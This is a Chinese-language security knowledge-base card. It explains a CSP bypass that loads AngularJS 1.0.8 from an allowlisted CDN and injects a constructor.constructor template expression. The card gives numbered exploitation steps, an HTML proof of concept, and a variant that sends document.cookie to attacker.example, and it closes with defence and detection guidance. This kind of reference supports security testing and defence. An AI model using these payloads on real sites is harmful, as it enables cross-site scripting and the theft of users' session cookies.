---
id: web-generic-xss-csp-allowlist-cdn-angularjs-template-injection
title: CSP 白名单 CDN + unsafe-eval 加载低版本 AngularJS 1.0.8：ng-app 花括号模板注入 constructor.constructor 执行任意 JS 绕过 CSP
type: scenario
domain: web
path: web/generic/xss
technique: csp-allowlist-cdn-angularjs-template-injection
tags:
- xss
- csp
- csp-bypass
- angularjs
- template-injection
- allowlist
- cdn
- unsafe-eval
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T15:47:49+08:00'
  notes: 已对照原文核对：CSP script-src 含 unsafe-eval 且白名单 cdnjs 时加载 angular.js 1.0.8，ng-app {{constructor.constructor('alert(document.cookie)')()}} 模板注入，exp 与原文逐字一致；原文无执行截图（引用公开案例），卡内已标 confidence medium 与需复测说明；无 CVE、无版本；dedup related 候选均为不同 technique。
url: /docs/web/generic/xss/web-generic-xss-csp-allowlist-cdn-angularjs-template-injection/
draft: false
kb_aliases:
- AngularJS 模板注入绕 CSP
- cdnjs angular 1.0.8 CSP bypass
- ng-app constructor.constructor
- 允许列表 AngularJS gadget
- CSP unsafe-eval angular
---

## 一句话结论

当页面 CSP 的 `script-src` 放行了某个托管前端库的 CDN（如 `https://cdnjs.cloudflare.com`）且包含 `'unsafe-eval'`（原文示例 `default-src 'self'; script-src 'unsafe-eval' https://cdnjs.cloudflare.com`）时，攻击者注入 `<script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.min.js>` 与 `<div ng-app>{{constructor.constructor('alert(document.cookie)')()}}</div>`：白名单 CDN 上的旧版 AngularJS 会求值 `{{ }}` 模板表达式，用 `constructor.constructor` 逃出表达式沙箱拿到 Function 执行任意 JS，从而绕过 CSP。

## 原理

- **白名单信任的是来源**：CSP 的 host 允许列表让来自该 CDN 的任意脚本被执行，即使页面没有 nonce、也禁止内联；旧版库本身就成了可用的"脚本执行原语"。
- **旧版 AngularJS 的模板求值**：`ng-app` 启动后，AngularJS 会扫描页面并把 `{{ ... }}` 当作表达式求值（原文选用 `angular.js/1.0.8`，沙箱较老）。
- **沙箱逃逸**：表达式里可以用 `constructor.constructor` 取到 `Function` 构造函数（如 `''.constructor.constructor('alert(document.cookie)')()`），绕过 Angular 对 `window`/`document` 的表达式级限制，直接执行任意 JS；`unsafe-eval` 则使 Angular 内部的表达式编译（基于 Function/eval）不被 CSP 拦截。
- **原文展示的注入片段**（HackMD 案例的公开 exp；`<!-- foo="-->` 用于适配原注入点上下文的注释/引号闭合，实际按注入点调整）：

```html
<meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'unsafe-eval' https://cdnjs.cloudflare.com;">
<!-- foo="-->
<script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.min.js>
</script>
<div ng-app>
    {{constructor.constructor('alert(document.cookie)')()}}
</div>
```

- **说明**：原文无本地执行截图，属引用公开绕过案例的 exp（"低版本 AngularJS 模板注入绕 CSP"）；CDN 现存版本、AngularJS 版本差异与 unsafe-eval 的实际必要性需按目标环境验证，故 confidence 记 medium。

## 触发条件

- CSP `script-src` 允许列表放行一个可公开访问旧版 AngularJS 的 CDN（cdnjs 等）或其它第三方托管域；
- CSP 包含 `'unsafe-eval'`（否则 Angular 表达式编译/Function 调用被拦）；
- 页面存在 HTML 注入点，可插入 `<script src=...>` 与带 `ng-app` 的元素；
- 所引用的 AngularJS 版本存在可用的 `constructor.constructor` 逃逸（原文 1.0.8）；
- 浏览器按 CSP 来源加载白名单 CDN 脚本（未用 nonce/hash/strict-dynamic 把来源收窄到具体脚本）。

## 利用步骤

1. 读响应头确认 CSP：`script-src` 是否放行 cdnjs 等托管域 + 是否含 `'unsafe-eval'`；
2. 确认注入点上下文（能注入 HTML 标签/脚本标签）；
3. 注入 `<script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.min.js></script>` 让 AngularJS 从白名单加载；
4. 注入 `<div ng-app>{{constructor.constructor('alert(document.cookie)')()}}</div>`；
5. 浏览器加载 AngularJS 并求值表达式，`alert` 弹 cookie；可替换为 `constructor.constructor('location.href="//vps/?"+document.cookie')()` 完成外带。

## PoC

```html
<!-- 目标 CSP：default-src 'self'; script-src 'unsafe-eval' https://cdnjs.cloudflare.com -->
<script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.min.js></script>
<div ng-app>
    {{constructor.constructor('alert(document.cookie)')()}}
</div>
```

外带变体：

```html
<div ng-app>
    {{constructor.constructor('location.href="//attacker.example/?"+document.cookie')()}}
</div>
```

## 变体与关联

- 变体：其它白名单域上托管的老版本前端库（AngularJS 其它旧版本、允许表达式求值的模板/组件库等）可按同一思路作为 gadget；也可把 AngularJS 从自建 CDN/对象存储加载，只要该域在 CSP 白名单内。
- 关联：[[web-generic-xss-angularjs-sandbox-escape]]（AngularJS `constructor.constructor` 沙箱逃逸本身，不涉及 CSP 白名单）、[[web-generic-xss-angularjs-profile-name-interpolation-window-name-eval-self-privilege-escalation]]（`{{ }}` 插值型 XSS）、[[web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget]]（同属"CSP 允许列表域上的旧库 gadget 绕过"，该卡为 jQuery/youtube.js DOM XSS gadget + unsafe-eval）、[[web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback]]（白名单域回调函数反射）。
- 边界：CSP 无 `'unsafe-eval'`、使用 nonce/hash + `strict-dynamic` 或精确路径+SRI 收窄白名单、CDN 下线旧版本、AngularJS 版本已不可用该逃逸、页面无 HTML 注入点时，该绕过不成立。

## 检测与防御

- 防御：CSP 不要放行通配 CDN/整个第三方域，改用 nonce/hash + `'strict-dynamic'`，去掉 `'unsafe-eval'`；必须用白名单时精确到具体脚本 URL 并加 SRI。
- 防御：升级/移除低版本 AngularJS 等前端库；对注入点做 HTML 转义；审计 CSP 中允许的域名是否托管了可被攻击者复用 gadget 的老库；避免在页面引入未使用的前端框架。
- 检测：CSP 违规报告与代理/日志中出现从白名单 CDN 加载旧版库（如 `angular.js/1.0.8`）的异常请求；页面响应/注入参数中包含 `ng-app`、`{{constructor.constructor`、`constructor.constructor(`、`'unsafe-eval'` 相关异常脚本加载。
